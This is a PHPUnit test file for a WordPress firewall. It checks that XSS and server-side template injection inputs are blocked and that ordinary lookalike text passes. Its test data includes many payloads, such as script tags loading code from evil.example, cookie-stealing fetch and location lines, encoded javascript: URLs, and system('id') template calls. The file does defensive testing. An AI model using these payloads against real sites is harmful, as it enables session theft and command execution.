<?php

declare(strict_types=1);

namespace ShieldX\Tests;

use PHPUnit\Framework\TestCase;
use ShieldX\Security\MinimalWaf;
use ShieldX\Security\WafSettings;

/** Scripts, event handlers, page markup and templates in requests, and the ordinary texts that look like them. */
final class WafScriptCoverageTest extends TestCase
{
    /** @var array<int,mixed> */
    private $globals = [];

    protected function setUp(): void
    {
        $this->globals = [$_SERVER, $_POST, $_GET];
    }

    protected function tearDown(): void
    {
        [$_SERVER, $_POST, $_GET] = $this->globals;
    }

    /**
     * Reads a request from the PHP globals, as WordPress delivers them, and evaluates it in enforce mode. PHP keeps the
     * raw text of a body in php://input, which a test cannot fill, so $body is added afterwards.
     *
     * @param array<string,string> $headers
     * @param array<string,mixed>|null $post
     * @return array<string,mixed>
     */
    private function send(string $uri, array $headers = [], ?array $post = null, ?string $body = null, string $type = 'application/json'): array
    {
        $settings = new WafSettings(['mode' => 'enforce']);
        $_SERVER = ['REQUEST_METHOD' => $post === null && $body === null ? 'GET' : 'POST', 'REQUEST_URI' => $uri, 'QUERY_STRING' => explode('?', $uri, 2)[1] ?? '', 'HTTP_HOST' => 'example.test',
            'REMOTE_ADDR' => '203.0.113.9', 'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0', 'HTTP_ACCEPT' => 'text/html,*/*'];
        foreach ($headers as $name => $value) {
            $_SERVER['HTTP_' . strtoupper(str_replace('-', '_', $name))] = $value;
        }
        $_POST = $post ?? [];
        if ($post !== null) {
            $_SERVER += ['CONTENT_TYPE' => 'application/x-www-form-urlencoded', 'CONTENT_LENGTH' => (string) strlen(http_build_query($post))];
        }
        foreach ([&$_SERVER, &$_POST] as &$list) {
            array_walk_recursive($list, static function (&$value): void {
                $value = addslashes((string) $value);
            });
        }
        unset($list);
        $request = MinimalWaf::requestFromGlobals($settings, $post !== null);
        if ($body !== null) {
            $request = ['body' => $body, 'content_type' => $type, 'body_sources' => ['raw_body']] + $request;
        }

        return (new MinimalWaf(null, $settings))->evaluate($request);
    }

    /** @return array<string,array<string,mixed>> */
    private function results(string $text): array
    {
        return [
            'search' => $this->send('/?s=' . rawurlencode($text)),
            'shop search' => $this->send('/?s=' . urlencode($text) . '&post_type=product'),
            'comment' => $this->send('/wp-comments-post.php', [], ['author' => 'Ann', 'comment' => $text, 'comment_post_ID' => '5']),
            'nested field' => $this->send('/wp-admin/admin-ajax.php', [], ['action' => 'x', 'data' => ['note' => $text]]),
            'plugin form' => $this->send('/x', [], null, http_build_query(['note' => $text, 'z' => 'y']), 'application/x-www-form-urlencoded'),
            'JSON' => $this->send('/wp-json/x/v1/y', [], null, (string) json_encode(['note' => $text, 'z' => 'y'])),
            'referer' => $this->send('/', ['Referer' => 'https://example.test/?s=' . rawurlencode($text)]),
            'cookie' => $this->send('/', ['Cookie' => 'a=1; last_search=' . rawurlencode($text) . '; b=2']),
        ];
    }

    /** @param array<int,string> $texts */
    private function assertStopped(string $rule, array $texts, string $action = 'block'): void
    {
        foreach ($texts as $text) {
            foreach ($this->results($text) as $form => $result) {
                $name = $form . ': ' . $text;
                self::assertSame($action, $result['action'], $name);
                self::assertContains($rule, array_merge($result['blocking_rules'], $result['challenge_rules']), $name);
                self::assertSame([false, []], [$result['budget_exhausted'], $result['pcre_errors']], $name);
            }
        }
    }

    /** @param array<int,string> $texts */
    private function assertAllowed(array $texts): void
    {
        foreach ($texts as $text) {
            foreach ($this->results($text) as $form => $result) {
                self::assertSame(['log', [], false], [$result['action'], $result['rules'], $result['budget_exhausted']], $form . ': ' . $text);
            }
        }
    }

    public function testAScriptTagWithoutItsEndIsStopped(): void
    {
        $this->assertStopped('SX-WAF-CRS-003', [
            '<script src=//evil.example/x.js x="', '"><script src=https://evil.example/x.js data-x="', '<script src=//evil.example/x.js ', '<script/src=//evil.example/x.js x="', '<script async src=\\\\evil.example x="',
            '<svg><script href=//evil.example/x.js x="', '<svg><script xlink:href=//evil.example/x.js x="', '<ScRiPt SRC = " //evil.example/x.js" ', '<script a="b"src=x.js c="', '<script src=?callback=x y="',
        ]);
        self::assertSame('block', $this->send('/search/' . rawurlencode('<script src=//evil.example/x.js x="') . '/')['action']);
        self::assertSame('block', $this->send('/', ['Cookie' => 'pref=' . rawurlencode('<script src=//evil.example/x.js x="')])['action']);
        $this->assertAllowed([
            'You can use SELECT * FROM table WHERE id = 1 in MySQL, or the <script> tag in HTML.', 'the <script tag is missing', 'Add <script async to the tag', 'I pasted <script src into the box and nothing happened',
            'My page shows "<script src=" as text', 'Please remove the <script tag from my header, src = unknown', 'the <script src= does not load. See picture.png', 'Where do I put <script defer? In header.php or footer.php?',
            'Put the <script in the footer. My site: href=https://example.com',
        ]);
    }

    public function testAScriptAddressWithIgnoredSignsIsStopped(): void
    {
        $this->assertStopped('SX-WAF-CRS-003', [
            '<iframe src="java&#9;script:parent.location=\'//evil.example/?\'+parent.document.cookie">', '<iframe src="&#106avascript:import(\'//evil.example/x.js\')">', "<a href=\"java\tscript:import('//evil.example/x.js')\">click</a>",
            "java\tscript:import(1)", "java\nscript:import(1)", "\njavascript:import(1)", 'javascript&#58import(1)', 'javascript&#x3aimport(1)', 'java&Tab;script:import(1)', 'java&NewLine;script&colon;import(1)', '&#0000106&#97vascript:import(1)',
            '<iframe src="java&#13;script:import(\'//evil.example/x.js\')">', '<iframe src="java&#xD;script:import(\'//evil.example/x.js\')">', '<iframe src="jav&#x0D;ascript:parent.location=\'//evil.example/\'">', '<iframe src="javascript&#13;:import(1)">',
            'java&#13script:import(1)', "javascript\n:import(1)", "javascript\t:import(1)", '<iframe src="javascript:name i&#13;n import(\'//evil.example/x.js\')">', '<iframe src="javascript:name i&#xD;n [parent.location=name]">',
            '<iframe src="data:text/html&#59;base64,PHN2">', '<iframe src="data:text/html&comma;hello">', '<iframe src="data:text/html&semi;base64&comma;PHN2">',
        ]);
        self::assertSame('block', $this->send('/go?return=java%09script:import(1)')['action']);
        foreach (['java\\u0026#9;script:import(1)', 'java\\u0026#13;script:import(1)', 'javascript\\u0026colon;import(1)'] as $text) {
            self::assertSame('block', $this->send('/wp-json/x/v1/y', [], null, '{"t":"' . $text . '"}')['action'], $text);
        }
        $this->assertAllowed(["Phone: 12&#13;Name: Ann", 'Line one&#13;&#10;Line two', 'Fish &#38; chips, 5 &#8364 each']);
    }

    public function testATitleWithTheWordJavaScriptIsOrdinaryText(): void
    {
        $this->assertAllowed([
            'JavaScript: The Good Parts', 'Is this course about JavaScript: the basics?', 'I recommend Eloquent JavaScript: A Modern Introduction to Programming', 'Skills: PHP, JavaScript: 5 years, CSS', 'JavaScript: The Definitive Guide (7th edition)',
            'JavaScript: Basics', 'JavaScript: Tips & Tricks', "JavaScript: what's new in 2026?", 'JavaScript: if you want to learn', 'JavaScript: Client-side form checks', "Kurs JavaScript: Einf\u{fc}hrung", "JavaScript: Grundlagen und \u{dc}bungen",
            'JavaScript : les bases du langage', "JavaScript: gu\u{ed}a completa para principiantes", 'JavaScript: panduan lengkap untuk pemula', "JavaScript: \u{6743}\u{5a01}\u{6307}\u{5357}", "JavaScript: \u{4ece}\u{5165}\u{95e8}\u{5230}\u{7cbe}\u{901a}\u{ff0c}\u{7b2c}2\u{7248}",
            "JavaScript: \u{622}\u{645}\u{648}\u{632}\u{634} \u{6a9}\u{627}\u{645}\u{644}", "JavaScript: Basics \u{2013} part 1", '<img src="https://example.test/a.jpg" alt="JavaScript: The Good Parts">', '<h2>JavaScript: The Good Parts</h2>',
            'metadata: text/html', 'Our export sends data: text/html and text/plain parts',
        ]);
        self::assertSame([], $this->send('/?s=JavaScript:+The+Good+Parts')['rules']);
        self::assertSame([], $this->send('/product/book/', ['Referer' => 'https://example.test/?s=JavaScript:+Basics&post_type=product'])['rules']);
        // Everything that a browser could run stays an attack.
        $this->assertStopped('SX-WAF-CRS-003', [
            'javascript:', 'javascript:void(0)', 'javascript: import("//evil.example/x.js")', 'javascript:name', 'javascript: name', 'javascript:window.name', 'javascript:typeof name', 'javascript:Math, name', 'javascript:a in import(1)',
            "javascript:a i\nn import(1)", 'javascript:a instanceof import(1)', "javascript:Basics\nimport(1)", 'javascript:Basics;import(1)', 'javascript:Basics&import(1)', 'javascript:a+import(1)', 'javascript:x/* a b */,import(1)',
            "javascript:a\u{2028}import(1)", "javascript:typeof\u{a0}name", 'javascript:The Good Parts javascript:import(1)', '<img src=x title="javascript:import(1)">', 'data:text/html,<b>x', 'data:text/html;base64,PHN2Zz4=', '<object data="data:text/html ,x">',
        ]);
        // The next field of a request says nothing about the address.
        self::assertSame('block', $this->send('/?u=javascript:name&two%20words=1')['action']);
        self::assertSame('block', $this->send('/x', [], null, 'u=javascript:name&two%20words=We+need+rooms', 'application/x-www-form-urlencoded')['action']);
        self::assertSame('block', $this->send('/wp-comments-post.php', [], ['u' => 'javascript:name', 'two words' => 'We need rooms'])['action']);
        self::assertSame('block', $this->send('/', ['Cookie' => 'u=javascript:name; two=We need rooms'])['action']);
    }

    public function testLongEventNamesAreStoppedAndOrdinaryWordsPass(): void
    {
        $this->assertStopped('SX-WAF-CRS-003A', [
            '<x oncontentvisibilityautostatechange=import("//evil.example/x.js") style=display:block;content-visibility:auto>', '<video src=v.mp4 onwebkitcurrentplaybacktargetiswirelesschanged=import(1)>', '<b ononline=x>', '" onfuture=run',
        ], 'challenge');
        $this->assertAllowed(['online = yes', 'Status: online=yes', 'online=true', 'Venue: onsite=no, remote=yes', 'Please set ongoing = true for my subscription', 'onsale = 1', 'The onboard = 2 cameras', 'onion = 2, garlic = 1']);
        self::assertSame([], $this->send('/courses/?online=yes&onsite=no&onsale=1')['rules']);
    }

    public function testLongFieldNamesThatStartWithOnAreAllowed(): void
    {
        foreach (['onsaleproductsinthisshop', 'oncheckoutredirecttothankyoupage', 'onlyshowproductsthatareinstock', 'on' . str_repeat('a', 48)] as $name) {
            self::assertSame([], $this->send('/wp-admin/admin-ajax.php', [], ['action' => 'save', $name => '1'])['rules'], 'ajax ' . $name);
            self::assertSame([], $this->send('/contact/', [], ['a' => 'b', $name => '1'])['rules'], 'contact ' . $name);
            self::assertSame([], $this->send('/?a=b&' . $name . '=1')['rules'], 'address ' . $name);
            self::assertContains('SX-WAF-CRS-003A', $this->send('/contact/', [], ['a' => '<x ' . $name . '=alert(1)>', $name => '1'])['challenge_rules'], 'value ' . $name);
        }
    }

    public function testTheEndOfATextInAScriptIsStopped(): void
    {
        $this->assertStopped('SX-WAF-CRS-003', [
            "'-alert(1)-'", "' - alert(1) - '", "'*alert(1)*'", '"/alert(1)/"', "'%alert(1)%'", "'|alert(1)|'", "'&&alert(1)&&'", "'||alert(1)||'", "'?alert(1):'", "'==alert(1)=='", "'^alert(1)^'", "'-(alert)(1)-'", "'-Function('x')()-'",
            '"+import("//evil.example/x.js")+"', "'-fetch('//evil.example/?'+document.cookie)-'", "';fetch('//evil.example/?'+document.cookie)//", "';location='//evil.example/?'+document.cookie;//", "';document.location='//evil.example/'//",
            "';location.href='https://evil.example/';//", "';location=name//", "';location.assign('//evil.example')//",
            "'}-alert(1)-{'", "')-alert(1)-('", '")-alert(1)-("', "']-alert(1)-['", "'))-alert(1)//", "');fetch('//evil.example')//", "');import('//evil.example/x.js')//", "\"});location='//evil.example/'+document.cookie;//",
            "test'-alert(1)-'test", "'-alert(1);var a='", '",alert(1),"', '"?alert(1):"',
        ]);
        $this->assertAllowed([
            "Rock 'n' Roll - eval (1999)", 'He said "no" - alert (red) was shown', 'He asked "when?" - import(duty) is extra', '"Hotel", location: Paris', "The 'best' location = Berlin, Mitte", '"red shoes"&location=Berlin', 'name="x"; location=Berlin',
            'She wrote "ok", fetch (dog) later', "O'Reilly, import (2 pcs)", 'Title: "A" - Function (maths) explained', '[map title="Shop" location="Berlin"]', '{"a":"x","b":"import(1)"}', "Methods I call \"slow\"\n- fetch() on load\n- import() later",
            "const url = '/api/items';\nfetch(url).then(r => r.json());", "if (e.key === 'Enter' && fetch('/a')) {}", '<h3 class="wp-block-heading">fetch() explained</h3>', '<code class="x">Function(a) and import(b)</code>',
            'print("Result:",eval(input()))', 'print("%d"%eval("2*3"))', 'x==""?alert("Empty"):form.submit()', 'Promise.all(["a",fetch("/b")])', '{"home":import("./home.js"),"about":import("./about.js")}', '"use strict";fetch("/api").then(r=>r.json())',
            "const a='x';fetch(a)", "var u='/thanks';location.href='/thanks';", '"Customs" - import(25%)', 'The "new"/import(old) folder', 'if(a=="x"&&confirm("Sure?")){send();}', 'if(a=="x"||confirm("Sure?")){b="";c="Total: ";}', "var u='x';location.href='/';", 'if(a=="x"&&confirm("Sure?"))z="Total: ";', "document.querySelector('#a');fetch('/b')", 'let r = "a"/eval("2")',
        ]);
        foreach (['"+import("//evil.example/x.js")+"', "'-alert(1)-'", '"-alert(1)-"'] as $text) {
            self::assertSame('block', $this->send('/x', [], null, (string) json_encode(['m' => json_encode(['n' => $text])]))['action'], $text);
        }
        self::assertSame([], $this->send('/x', [], null, (string) json_encode(['m' => json_encode(['n' => 'print("%d"%eval("2*3"))', 'e' => '', 'f' => ['']])]))['rules']);
        self::assertSame([], $this->send('/wp-json/wp/v2/posts/7', [], null, '{"title":"Use fetch: x=\'a\';fetch(x)","content":"<!-- wp:paragraph --><p>Hi</p><!-- /wp:paragraph -->"}')['rules']);
        self::assertSame([], $this->send('/x', [], null, '{"code":"print(\"%d\"%eval(\"2*3\"))","note":"","tags":[""]}')['rules']);
    }

    public function testPageMarkupWithoutScriptIsLoggedOnly(): void
    {
        foreach ([
            '<base href=//evil.example/>', '<meta http-equiv=refresh content="0;url=https://evil.example/login">', '<button form=loginform formaction=https://evil.example/collect>Continue</button>', '<style>@import url(//evil.example/x.css);</style>',
            '<link rel=stylesheet href=//evil.example/x.css>', '<div x-data x-init="load">', '<b hx-on:click="load">',
        ] as $text) {
            foreach (array_diff_key($this->results($text), ['referer' => 0, 'cookie' => 0]) as $form => $result) {
                self::assertSame(['log', ['SX-WAF-CRS-003B'], false], [$result['action'], $result['rules'], $result['would_block']], $form . ': ' . $text);
            }
        }
        $this->assertAllowed([
            'How do I set the <base> tag?', 'Add a <meta name="description" content="x"> tag', 'My <link> to the PDF is broken', 'What is formaction used for?', '<a href="https://a.test/" rel="nofollow">my site</a> <img src="https://a.test/b.jpg" alt="b">',
            '<!-- wp:html --><iframe width="560" height="315" src="https://www.youtube.com/embed/abc" title="Video" allow="autoplay; encrypted-media" allowfullscreen></iframe><!-- /wp:html -->',
            '<form action="https://x.list-manage.com/subscribe/post" method="post"><input type="email" name="EMAIL"></form>',
        ]);
    }

    public function testTemplateCallsAreStopped(): void
    {
        $attacks = [
            "{system('id')}", '{if phpinfo()}{/if}', "{if system('id')}{/if}", "{'id'|system}", '{"id;ls"|shell_exec}', "{!! system('id') !!}", '{!! 7*7 !!}', "<%= system('id') %>", '<%= 7*7 %>', '#{7*7}', '{php}system("id");{/php}', '{$smarty.version}',
            "{\$x=system('id')}", "{assign var=x value=system('id')}", "{if (system('id'))}{/if}", "{if 1 && system('id')}{/if}", '{$smarty.get.c|@exec}', "{function name='x(){};system(id);function '}{/function}", "{math equation='(\"\\163\\171\")(1)'}",
        ];
        $this->assertStopped('SX-WAF-CRS-008', $attacks);
        foreach ($attacks as $attack) {
            self::assertContains('SX-WAF-CRS-008', $this->send('/page/' . rawurlencode($attack) . '/')['blocking_rules'], $attack);
            self::assertContains('SX-WAF-CRS-008', $this->send('/', ['User-Agent' => 'Mozilla/5.0 ' . $attack])['blocking_rules'], $attack);
            self::assertContains('SX-WAF-CRS-008', $this->send('/', ['Cookie' => 'name=' . rawurlencode($attack)])['blocking_rules'], $attack);
        }
        $this->assertAllowed([
            'Price {incl. VAT} 20 EUR', '.btn { include: none; color: red }', 'if (x) { exec later }', 'int main() { system("pause"); }', 'void f() { system("cls"); g(); }', 'function run(a){return exec(a)}', 'Use <% and %> in classic ASP',
            '<% Response.Write("Hello") %>', '<%= data.title %>', 'Wow {!!! sale !!!}', 'Use {php} tags', '{name} and {email}', '{"cmd":"x"|json}', 'color: #{$brand}', 'I got 5 <3 and 2 %> off',
            'Solar for your home | System Design', 'Our people | Exec team', 'Brand|System|DE', 'Invoice | Assert AG', '{"title":"Alarm X200 | System for homes","id":12}', '{"a":"b","c":"5.1 | System"}',
            'it("works", () => { assert(true) })', 'list.each { exec("ls") }', 'fun check(x: Int) { assert(x > 0) }', 'myfun <- function(x) { system(paste("ls", x)) }', 'if ($x) { readfile($f) }',
            '{!! nl2br($text) !!}', '{!! Form::open() !!}', '{$smarty.now|date_format}', '<%= 24*60 %>', '{function name="menu"}', '{if $a eq "System (new)"}b{/if}', '{math equation="x + y" x=1 y=2}',
        ]);
    }

    public function testLongTextsStayFast(): void
    {
        foreach (['<script ', '<script src= ', 'javascript: a ', '"- ', '<a formaction', '<base h', '{system(', '{!!(', '{"x|', '&#106', '&#13', '"-alert(', '"-alert(1)', '";fetch(', '")', '<svg ', '<svg><script h', '{if ', '{assign ', '{math equation="', '{!!7*', '<%=11*'] as $unit) {
            $started = microtime(true);
            $result = $this->send('/wp-json/x/v1/y', [], null, str_repeat($unit, intdiv(32000, strlen($unit))));
            self::assertFalse($result['budget_exhausted'], $unit);
            self::assertLessThan(0.5, microtime(true) - $started, $unit);
        }
    }
}
